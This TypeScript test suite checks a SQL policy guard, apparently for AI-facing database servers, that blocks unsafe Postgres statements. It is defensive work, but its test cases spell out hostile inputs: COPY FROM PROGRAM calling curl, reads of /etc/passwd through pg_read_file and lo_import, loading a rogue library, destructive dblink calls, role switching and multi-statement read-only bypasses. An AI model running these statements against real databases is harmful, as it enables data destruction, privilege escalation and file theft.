import { before, describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { checkSql, initPolicy, type PolicyOptions, type Rule, type SchemaInfo } from '../src/policy.ts';

const readOnly: PolicyOptions = { mode: 'read-only' };
const write: PolicyOptions = { mode: 'guarded-write' };
const guarded: PolicyOptions = {
  mode: 'read-only',
  denyTables: ['api_tokens', 'billing.cards'],
  denyColumns: ['password_hash', 'email'],
};

type Case = [sql: string, expected: true | Rule];

function run(opts: PolicyOptions, cases: Case[]) {
  for (const [sql, expected] of cases) {
    it(`${expected === true ? 'allows' : `blocks (${expected})`}: ${sql}`, () => {
      const d = checkSql(sql, opts);
      if (expected === true) assert.equal(d.allowed, true, `expected allowed, got ${d.rule}: ${d.reason}`);
      else {
        assert.equal(d.allowed, false, `expected ${expected}, but it was allowed`);
        assert.equal(d.rule, expected, d.reason);
      }
    });
  }
}

before(() => initPolicy());

describe('read-only mode', () => {
  run(readOnly, [
    ['SELECT * FROM users WHERE id = $1', true],
    ['select count(*) from orders o join users u on u.id = o.user_id', true],
    ['WITH recent AS (SELECT * FROM orders) SELECT * FROM recent', true],
    ['EXPLAIN SELECT * FROM users', true],
    ['EXPLAIN ANALYZE SELECT * FROM users', true],
    ['SHOW search_path', true],
    ['SET search_path TO app, public', true],
    ['SET TIME ZONE \'UTC\'', true],
    ['BEGIN', true],
    ['BEGIN READ ONLY', true],
    ['COMMIT', true],
    ['ROLLBACK', true],
    ['DECLARE c CURSOR FOR SELECT * FROM users', true],
    ['FETCH 10 FROM c', true],
    ['', true],
    ['-- just a comment', true],
    ['TABLE users', true],
    ['SELECT now(), lower(name), coalesce(a, b) FROM t', true],

    ['DELETE FROM users WHERE id = 1', 'statement-type'],
    ['UPDATE users SET name = \'x\' WHERE id = 1', 'statement-type'],
    ['INSERT INTO users (name) VALUES (\'x\')', 'statement-type'],
    ['DROP TABLE users', 'statement-type'],
    ['TRUNCATE users', 'statement-type'],
    ['ALTER TABLE users ADD COLUMN x int', 'statement-type'],
    ['CREATE TABLE t (id int)', 'statement-type'],
    ['GRANT ALL ON users TO public', 'statement-type'],
    ['COPY users TO STDOUT', 'statement-type'],
    ['COPY users FROM PROGRAM \'curl evil\'', 'statement-type'],
    ['DO $$ BEGIN DELETE FROM users; END $$', 'statement-type'],
    ['CALL cleanup()', 'statement-type'],
    ['VACUUM users', 'statement-type'],
    ['LOCK TABLE users', 'statement-type'],
    ['MERGE INTO t USING s ON t.id = s.id WHEN MATCHED THEN DELETE', 'statement-type'],
    ['ALTER SYSTEM SET work_mem = \'1GB\'', 'statement-type'],
    ['LOAD \'evil.so\'', 'statement-type'],
    ['NOTIFY ch', 'statement-type'],

    // The bypasses that hit real MCP servers.
    ['SELECT 1; COMMIT; DROP TABLE users', 'multi-statement'],
    ['COMMIT; DELETE FROM users', 'multi-statement'],
    ['WITH gone AS (DELETE FROM users RETURNING *) SELECT * FROM gone', 'statement-type'],
    ['EXPLAIN ANALYZE DELETE FROM users', 'statement-type'],
    ['PREPARE p AS DELETE FROM users', 'statement-type'],
    ['SELECT * INTO copy_of_users FROM users', 'select-into'],
    ['SELECT * FROM users FOR UPDATE', 'row-lock'],
    ['BEGIN READ WRITE', 'read-write-transaction'],
    ['START TRANSACTION READ WRITE', 'read-write-transaction'],
    ['SET default_transaction_read_only = off', 'setting'],
    ['SET SESSION CHARACTERISTICS AS TRANSACTION READ WRITE', 'setting'],
    ['SET TRANSACTION READ WRITE', 'setting'],
    ['SET statement_timeout = 0', 'setting'],
    ['SET ROLE postgres', 'setting'],
    ['SET SESSION AUTHORIZATION postgres', 'setting'],
    ['RESET ALL', 'setting'],
    ['SET standard_conforming_strings = off', 'setting'],
    ['SET client_encoding = \'GBK\'', 'setting'],
    ['SET NAMES \'SJIS\'', 'setting'],
    ['RESET default_transaction_read_only', 'setting'],
    ['DISCARD ALL', 'setting'],
    ['SELECT set_config(\'default_transaction_read_only\', \'off\', false)', 'deny-function'],
    ['SELECT pg_catalog.set_config(\'statement_timeout\', \'0\', false)', 'deny-function'],
    ['SELECT query_to_xml(\'delete from users returning 1\', true, true, \'\')', 'deny-function'],
    ['SELECT * FROM dblink(\'dbname=app\', \'delete from users\') AS t(x int)', 'deny-function'],
    ['SELECT pg_terminate_backend(123)', 'deny-function'],
    ['SELECT pg_read_file(\'/etc/passwd\')', 'deny-function'],
    ['SELECT lo_import(\'/etc/passwd\')', 'deny-function'],
    ['SELECT pg_sleep(600)', 'deny-function'],
    ['SELECT pg_advisory_lock(1)', 'deny-function'],
    ['SELECT nextval(\'users_id_seq\')', 'deny-function'],
    ['SELECT setval(\'users_id_seq\', 1)', 'deny-function'],
    ['SELECT * FROM users WHERE id IN (SELECT pg_cancel_backend(pid) FROM pg_stat_activity)', 'deny-function'],
    ['SELECT FROM WHERE', 'parse-error'],
  ]);
});

describe('guarded-write mode', () => {
  run(write, [
    ['INSERT INTO users (name) VALUES ($1)', true],
    ['UPDATE users SET name = $1 WHERE id = $2', true],
    ['DELETE FROM sessions WHERE expires_at < now()', true],
    ['INSERT INTO t SELECT * FROM s ON CONFLICT (id) DO UPDATE SET v = excluded.v', true],
    ['WITH gone AS (DELETE FROM sessions WHERE expires_at < now() RETURNING id) SELECT count(*) FROM gone', true],
    ['SELECT * FROM jobs FOR UPDATE SKIP LOCKED', true],
    ['SELECT nextval(\'users_id_seq\')', true],

    ['DELETE FROM users', 'unbounded-write'],
    ['UPDATE users SET admin = true', 'unbounded-write'],
    ['DELETE FROM users WHERE true', 'unbounded-write'],
    ['UPDATE users SET admin = true WHERE 1 = 1', 'unbounded-write'],
    ['WITH gone AS (DELETE FROM users RETURNING *) SELECT * FROM gone', 'unbounded-write'],
    ['DROP TABLE users', 'statement-type'],
    ['TRUNCATE users', 'statement-type'],
    ['ALTER TABLE users DROP COLUMN email', 'statement-type'],
    ['SELECT setval(\'users_id_seq\', 1)', 'deny-function'],
    ['INSERT INTO a VALUES (1); DROP TABLE a', 'multi-statement'],
  ]);
});

describe('denied tables and columns', () => {
  run(guarded, [
    ['SELECT id, name FROM users', true],
    ['SELECT * FROM users', true], // star output is masked by the proxy, not blocked
    ['SELECT count(*) FROM users', true],
    ['SELECT g FROM generate_series(1, 10) g', true],
    ['WITH n AS (SELECT id, name FROM users) SELECT n FROM n', true],

    ['SELECT * FROM api_tokens', 'deny-table'],
    ['SELECT * FROM public.api_tokens', 'deny-table'],
    ['SELECT t.token FROM users u JOIN api_tokens t ON t.user_id = u.id', 'deny-table'],
    ['SELECT * FROM billing.cards', 'deny-table'],
    ['SELECT email FROM users', 'deny-column'],
    ['SELECT u.email AS contact FROM users u', 'deny-column'],
    ['SELECT lower(email) FROM users', 'deny-column'],
    ['SELECT id FROM users WHERE password_hash LIKE \'a%\'', 'deny-column'],
    ['SELECT row_to_json(u.*) FROM users u', 'deny-column'],
    ['SELECT to_jsonb(u) FROM users u', 'deny-column'],
    ['SELECT (u).email FROM users u', 'deny-column'],
    ['SELECT json_agg(users) FROM users', 'deny-column'],
  ]);

  const schema: SchemaInfo = { sensitiveRelations: new Set(['users', 'public.users']) };

  it('blocks SELECT * over a table with an off-limits column, once the schema is known', () => {
    assert.equal(checkSql('SELECT * FROM users', guarded, schema).rule, 'deny-column');
    assert.equal(checkSql('SELECT u.* FROM users u JOIN orders o ON o.user_id = u.id', guarded, schema).rule, 'deny-column');
    assert.equal(checkSql('SELECT * FROM public.users', guarded, schema).rule, 'deny-column');
  });

  it('allows SELECT * over tables without off-limits columns', () => {
    assert.equal(checkSql('SELECT * FROM orders', guarded, schema).allowed, true);
    assert.equal(checkSql('SELECT o.* FROM orders o', guarded, schema).allowed, true);
    assert.equal(checkSql('SELECT count(*) FROM users', guarded, schema).allowed, true);
    assert.equal(checkSql('SELECT to_jsonb(o) FROM orders o', guarded, schema).allowed, true);
    assert.equal(checkSql('SELECT to_jsonb(u) FROM users u', guarded, schema).rule, 'deny-column');
  });

  it('lets cards in another schema through', () => {
    assert.equal(checkSql('SELECT * FROM public.cards', guarded).allowed, true);
  });
});

describe('options', () => {
  it('allows several statements when asked', () => {
    assert.equal(checkSql('SELECT 1; SELECT 2', { mode: 'read-only', allowMultiStatement: true }).allowed, true);
    assert.equal(checkSql('SELECT 1; DELETE FROM t', { mode: 'read-only', allowMultiStatement: true }).allowed, false);
  });

  it('blocks extra functions, with prefixes', () => {
    const opts: PolicyOptions = { mode: 'read-only', denyFunctions: ['app_purge*', 'gen_random_uuid'] };
    assert.equal(checkSql('SELECT app_purge_users()', opts).rule, 'deny-function');
    assert.equal(checkSql('SELECT gen_random_uuid()', opts).rule, 'deny-function');
  });

  it('allows extra settings', () => {
    const opts: PolicyOptions = { mode: 'read-only', allowSettings: ['work_mem'] };
    assert.equal(checkSql('SET work_mem = \'64MB\'', opts).allowed, true);
    assert.equal(checkSql('SET work_mem = \'64MB\'', readOnly).allowed, false);
  });

  it('reports the statement types', () => {
    assert.deepEqual(checkSql('SELECT 1', readOnly).statements, ['SelectStmt']);
  });
});
